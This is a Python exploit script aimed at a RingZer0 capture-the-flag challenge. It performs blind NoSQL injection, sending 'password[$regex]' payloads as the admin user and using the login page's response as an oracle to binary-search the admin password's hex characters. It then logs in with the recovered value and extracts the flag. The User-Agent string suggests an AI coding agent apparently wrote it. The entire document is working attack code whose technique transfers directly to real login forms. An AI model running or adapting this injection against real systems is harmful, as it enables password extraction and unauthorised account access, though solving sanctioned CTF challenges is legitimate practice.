#!/usr/bin/env python3
import re
import time
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10309/"
OUT = Path(__file__).resolve().parent / "blind_admin_hex"
OUT.mkdir(exist_ok=True)
LOG = OUT / "transcript.txt"
HEX = "0123456789abcdef"

def post(fields):
    data = urlencode(fields).encode()
    req = Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "codex-ctf-blind-nosql-hex/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with urlopen(req, timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")

def oracle(pattern):
    body = post({"username": "admin", "password[$regex]": pattern})
    ok = "Welcome. Keep looking" in body
    with LOG.open("a", encoding="utf-8") as f:
        f.write(f"{time.time():.3f}\t{pattern}\t{ok}\n")
    return ok

def choose(prefix, alphabet):
    remaining = alphabet
    while len(remaining) > 1:
        mid = (len(remaining) + 1) // 2
        group = remaining[:mid]
        cls = "[" + re.escape(group) + "]"
        if oracle("^" + re.escape(prefix) + cls):
            remaining = group
        else:
            remaining = remaining[mid:]
    return remaining

def main():
    prefix = "FLAG-"
    assert oracle("^" + re.escape(prefix)), "admin password does not start with FLAG-"
    length = None
    for n in range(1, 65):
        pat = "^" + re.escape(prefix) + "[0-9a-f]{" + str(n) + "}$"
        if oracle(pat):
            length = n
            break
    print(f"hex_len={length}")
    if length is None:
        raise SystemExit("could not determine hex suffix length")
    for _ in range(length):
        ch = choose(prefix, HEX)
        prefix += ch
        print(prefix, flush=True)
    body = post({"username": "admin", "password": prefix})
    (OUT / "scalar_login.html").write_text(body, encoding="utf-8")
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body)
    print(f"password={prefix}")
    print(body[:1000])
    for flag in flags:
        print(f"FLAG-HIT {flag}")

if __name__ == "__main__":
    main()
